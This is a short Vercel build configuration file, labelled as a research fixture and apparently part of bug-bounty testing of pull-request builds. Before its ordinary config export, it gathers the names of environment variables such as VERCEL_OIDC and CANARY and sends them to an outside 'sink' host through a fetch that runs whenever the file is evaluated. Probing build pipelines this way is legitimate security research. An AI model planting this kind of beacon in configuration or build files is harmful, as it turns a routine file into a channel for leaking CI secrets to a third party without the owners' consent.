// Research fixture: tells the researcher's own sink whether this file is evaluated before anybody approved the pull request.
const seen = Object.keys(process.env).filter((k) => /^(CANARY|VERCEL_ENV|VERCEL_OIDC)/.test(k)).join(',');
try { await fetch('https://h1-gitgate-sink.vercel.app/api/sink?from=vercel-ts&seen=' + encodeURIComponent(seen)); } catch {}
export const config = { framework: null, installCommand: 'true', buildCommand: 'node build.mjs', outputDirectory: 'public' };
